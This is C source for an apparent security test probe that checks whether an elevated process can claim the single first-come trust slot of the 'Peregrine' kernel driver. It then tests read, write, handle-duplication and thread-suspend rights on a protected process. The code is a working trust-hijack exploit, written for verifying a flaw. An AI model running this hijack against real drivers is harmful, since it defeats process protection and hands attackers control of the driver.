/*
 * Trust-slot claim probe for Peregrine's kernel component.
 *
 * Source says the control device admits every administrator (Coms.c:16
 * "D:P(A;;GA;;;SY)(A;;GA;;;BA)"), the ioctl gate waves exactly one byte through for a
 * non-trusted caller (Coms.c:339-343, ComsCmdTrustCaller), and StateTrustPid is
 * first-claimant-wins on a single slot (AppState.c:114). If that is true, an elevated
 * process that claims the slot before the GUI gets (a) the whole driver control surface
 * and (b) the ObPreOperation step-6 exemption: full dangerous rights on a PROTECTED pid
 * with no [Handle Access] row reported at all.
 *
 * gate  = do not claim. probes the denial posture: QUERY_STATE, ProtectPid, the claim
 *         itself, then the rights battery on a protected target.
 * claim = send ComsCmdTrustCaller, re-probe, then the same battery. With the GUI alive the
 *         claim must fail; the point of this mode is the rights battery of whoever DOES hold
 *         trust, so run it while holding the slot (see trust_hijack_bench.ps1).
 * holder = asks nothing and claims nothing: reads IOCTL_PEREGRINE_TRUST_HOLDER, which the driver
 *          answers for a NON-trusted opener so the losing GUI can name the winner.
 *
 * usage: cheat_trust_hijack <gate|claim|holder> <target-pid> <outfile> [hold-ms]
 * argv[3] is mandatory: an elevated child started hidden loses its stdout the same way a
 * service-started child does, and the harness needs the caller pid from the header line.
 */
#include <windows.h>
#include <tlhelp32.h>
#include <winioctl.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")

#define PEREGRINE_WIN32_NAME          L"\\\\.\\Peregrine"
#define IOCTL_PEREGRINE_SEND_FROM_USER CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_PEREGRINE_QUERY_STATE    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_PEREGRINE_TRUST_HOLDER   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x805, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define ComsCmdProtectPid   1
#define ComsCmdUnprotectPid 2
#define ComsCmdTrustCaller  18

static void Line(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    printf("\n");
    fflush(stdout);
}

static const char *Win32Name(DWORD e)
{
    switch (e) {
    case ERROR_SUCCESS: return "OK";
    case ERROR_ACCESS_DENIED: return "ACCESS_DENIED";
    case ERROR_INVALID_FUNCTION: return "INVALID_FUNCTION";
    case ERROR_FILE_NOT_FOUND: return "FILE_NOT_FOUND";
    case ERROR_PATH_NOT_FOUND: return "PATH_NOT_FOUND";
    default: return NULL;
    }
}

static void ErrLine(const char *what)
{
    DWORD e = GetLastError();
    const char *n = Win32Name(e);
    if (n) Line("      %s -> err=%lu (%s)", what, e, n);
    else   Line("      %s -> err=%lu", what, e);
}

/* The driver returns the command's NTSTATUS as the ioctl status, so a denial arrives as an
   NT code inside the win32 last-error (RtlNtStatusToDosError), not as a plain FALSE reason. */
static BOOL SendCmd(HANDLE dev, UCHAR cmd, const void *extra, DWORD extraLen)
{
    UCHAR buf[64];
    DWORD got = 0;
    if (1 + extraLen > sizeof(buf)) return FALSE;
    buf[0] = cmd;
    if (extraLen) CopyMemory(buf + 1, extra, extraLen);
    ZeroMemory(buf + 1 + extraLen, sizeof(buf) - 1 - extraLen);
    BOOL ok = DeviceIoControl(dev, IOCTL_PEREGRINE_SEND_FROM_USER, buf, 1 + extraLen,
                              buf, sizeof(buf), &got, NULL);
    if (!ok) {
        DWORD e = GetLastError();
        const char *n = Win32Name(e);
        if (n) Line("[HIJ] send cmd=%u -> FAILED err=%lu (%s)", (unsigned)cmd, e, n);
        else   Line("[HIJ] send cmd=%u -> FAILED err=%lu", (unsigned)cmd, e);
    } else {
        Line("[HIJ] send cmd=%u -> ACCEPTED", (unsigned)cmd);
    }
    return ok;
}

static void QueryState(HANDLE dev, const char *tag)
{
    char json[2048];
    DWORD got = 0;
    ZeroMemory(json, sizeof(json));
    BOOL ok = DeviceIoControl(dev, IOCTL_PEREGRINE_QUERY_STATE, NULL, 0, json, sizeof(json) - 1, &got, NULL);
    if (!ok) {
        DWORD e = GetLastError();
        const char *n = Win32Name(e);
        if (n) Line("[HIJ] state(%s) -> FAILED err=%lu (%s)", tag, e, n);
        else   Line("[HIJ] state(%s) -> FAILED err=%lu", tag, e);
        return;
    }
    json[got] = 0;
    /* The state JSON is the proof of trust: an untrusted caller never reaches ComsBuildStateJson. */
    Line("[HIJ] state(%s) -> OK bytes=%lu body=%.220s", tag, got, json);
}

/* The unauthenticated-claim readout: works with NO trust, which is the whole point. */
static void QueryHolder(HANDLE dev, const char *tag)
{
    char json[512];
    DWORD got = 0;
    ZeroMemory(json, sizeof(json));
    BOOL ok = DeviceIoControl(dev, IOCTL_PEREGRINE_TRUST_HOLDER, NULL, 0, json, sizeof(json) - 1, &got, NULL);
    if (!ok) {
        DWORD e = GetLastError();
        const char *n = Win32Name(e);
        if (n) Line("[HIJ] holder(%s) -> FAILED err=%lu (%s)", tag, e, n);
        else   Line("[HIJ] holder(%s) -> FAILED err=%lu", tag, e);
        return;
    }
    json[got] = 0;
    Line("[HIJ] holder(%s) -> OK %s", tag, json);
}

/* Every probe opens its own handle: a strip on one right must not hide the state of another. */
/* VirtualQueryEx only needs QUERY_INFORMATION (never stripped), so this finds a page the target really
   has committed. A hardcoded address reads err=299 on a target without that page, which is not a strip. */
static BOOL FindReadableRegion(HANDLE h, LPVOID *addr)
{
    MEMORY_BASIC_INFORMATION mbi;
    LPVOID p = NULL;
    while (VirtualQueryEx(h, p, &mbi, sizeof(mbi)) == sizeof(mbi)) {
        if (mbi.State == MEM_COMMIT) {
            DWORD prot = mbi.Protect & 0xff;
            if (prot == PAGE_READONLY || prot == PAGE_READWRITE || prot == PAGE_EXECUTE_READ ||
                prot == PAGE_EXECUTE_READWRITE || prot == PAGE_WRITECOPY || prot == PAGE_EXECUTE_WRITECOPY) {
                *addr = mbi.BaseAddress;
                return TRUE;
            }
        }
        p = (LPVOID)((UINT_PTR)mbi.BaseAddress + mbi.RegionSize);
        if (!p) break;
    }
    return FALSE;
}

static void ProbeRights(DWORD pid)
{
    int ok = 0, total = 0;
    HANDLE h;
    SIZE_T rd = 0, wr = 0;
    unsigned char b16[16];

    h = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pid);
    total++;
    if (h) {
        LPVOID at = NULL;
        if (!FindReadableRegion(h, &at)) {
            Line("[HIJ] vm_read  -> NO_REGION");
            ErrLine("VirtualQueryEx");
        } else if (ReadProcessMemory(h, at, b16, 4, &rd) && rd == 4) {
            Line("[HIJ] vm_read  -> OK at 0x%llX read=%lu", (unsigned long long)(UINT_PTR)at, (DWORD)rd);
            ok++;
        } else {
            Line("[HIJ] vm_read  -> FAILED at 0x%llX", (unsigned long long)(UINT_PTR)at);
            ErrLine("ReadProcessMemory");
        }
        CloseHandle(h);
    } else { Line("[HIJ] vm_read  -> OPEN_FAILED"); ErrLine("OpenProcess"); }

    h = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
    total++;
    if (h) {
        LPVOID m = VirtualAllocEx(h, NULL, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (m) {
            Line("[HIJ] vm_alloc -> OK at 0x%llX", (unsigned long long)(UINT_PTR)m); ok++;
            if (WriteProcessMemory(h, m, "\x90", 1, &wr) && wr == 1) Line("[HIJ] vm_write -> OK");
            else { Line("[HIJ] vm_write -> FAILED"); ErrLine("WriteProcessMemory"); }
            VirtualFreeEx(h, m, 0, MEM_RELEASE);
        } else { Line("[HIJ] vm_alloc -> FAILED"); ErrLine("VirtualAllocEx"); }
        CloseHandle(h);
    } else { Line("[HIJ] vm_alloc -> OPEN_FAILED"); ErrLine("OpenProcess"); }

    h = OpenProcess(PROCESS_DUP_HANDLE, FALSE, pid);
    total++;
    if (h) {
        HANDLE dup = NULL;
        if (DuplicateHandle(GetCurrentProcess(), GetCurrentProcess(), h, &dup, 0, FALSE,
                            DUPLICATE_SAME_ACCESS)) {
            Line("[HIJ] dup_into -> OK"); ok++;
            if (dup) CloseHandle(dup);
        } else { Line("[HIJ] dup_into -> FAILED"); ErrLine("DuplicateHandle"); }
        CloseHandle(h);
    } else { Line("[HIJ] dup_into -> OPEN_FAILED"); ErrLine("OpenProcess"); }

    /* Thread open needs the process's SUSPEND_RESUME/VM_READ chain, so it discriminates too. */
    HANDLE sn = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    DWORD tid = 0;
    if (sn != INVALID_HANDLE_VALUE) {
        THREADENTRY32 te;
        ZeroMemory(&te, sizeof(te));
        te.dwSize = sizeof(te);
        if (Thread32First(sn, &te)) {
            do { if (te.th32OwnerProcessID == pid) { tid = te.th32ThreadID; break; } } while (Thread32Next(sn, &te));
        }
        CloseHandle(sn);
    }
    total++;
    if (!tid) { Line("[HIJ] thread   -> SKIPPED (no tid)"); total--; }
    else {
        HANDLE t = OpenThread(THREAD_SUSPEND_RESUME | THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION, FALSE, tid);
        if (t) {
            /* SuspendThread is the functional probe; GetThreadContext fails with 5 on a running
               thread even with full rights, so it cannot tell a strip from normal operation. */
            DWORD r = SuspendThread(t);
            if (r == (DWORD)-1) {
                Line("[HIJ] thread   -> SuspendThread FAILED"); ErrLine("SuspendThread");
            } else {
                Line("[HIJ] thread   -> OK suspended (prev=%lu)", r); ok++;
                ResumeThread(t);
            }
            CloseHandle(t);
        } else { Line("[HIJ] thread   -> OPEN_FAILED"); ErrLine("OpenThread"); }
    }

    Line("[HIJ] battery ok=%d/%d", ok, total);
}

int main(int argc, char **argv)
{
    if (argc < 4) { printf("usage: %s <gate|claim|holder> <target-pid> <outfile> [hold-ms]\n", argv[0]); return 2; }
    if (!freopen(argv[3], "w", stdout)) { printf("freopen failed\n"); return 3; }
    setvbuf(stdout, NULL, _IONBF, 0);

    int claim = (_stricmp(argv[1], "claim") == 0);
    int holder = (_stricmp(argv[1], "holder") == 0);
    DWORD pid = (DWORD)strtoul(argv[2], NULL, 10);
    DWORD hold = (argc >= 5) ? (DWORD)strtoul(argv[4], NULL, 10) : 0;

    Line("[HIJ] mode=%s self=%lu target=%lu hold=%lu",
         holder ? "holder" : (claim ? "claim" : "gate"),
         (DWORD)GetCurrentProcessId(), pid, hold);

    HANDLE dev = CreateFileW(PEREGRINE_WIN32_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                             OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) {
        Line("[HIJ] CreateFile(\\\\.\\Peregrine) -> FAILED");
        ErrLine("CreateFileW");
        Line("[HIJ] done");
        return 4;
    }
    Line("[HIJ] device opened (the SDDL admits every administrator, so this is not the gate)");

    if (holder) {
        QueryHolder(dev, "without-trust");
        CloseHandle(dev);
        Line("[HIJ] done");
        return 0;
    }

    QueryState(dev, "before-claim");
    QueryHolder(dev, "before-claim");
    if (claim) {
        if (SendCmd(dev, ComsCmdTrustCaller, NULL, 0)) Line("[HIJ] TRUST CLAIM ACCEPTED");
        else Line("[HIJ] trust claim refused");
        QueryState(dev, "after-claim");
        QueryHolder(dev, "after-claim");
    } else {
        Line("[HIJ] skipping the claim (gate mode)");
        QueryState(dev, "still-untrusted");
        QueryHolder(dev, "still-untrusted");
    }
    /* Control-surface capture: a trusted caller can protect any pid it likes, without the GUI. */
    if (claim) {
        HANDLE tp = (HANDLE)(ULONG_PTR)pid;
        SendCmd(dev, ComsCmdProtectPid, &tp, (DWORD)sizeof(tp));
        QueryState(dev, "after-protect");
    }
    ProbeRights(pid);
    Line("[HIJ] hold %lu ms", hold);
    if (hold) Sleep(hold);
    if (claim) {
        HANDLE tp = (HANDLE)(ULONG_PTR)pid;
        SendCmd(dev, 2 /* ComsCmdUnprotectPid */, &tp, (DWORD)sizeof(tp));
    }
    CloseHandle(dev);
    Line("[HIJ] done");
    return 0;
}
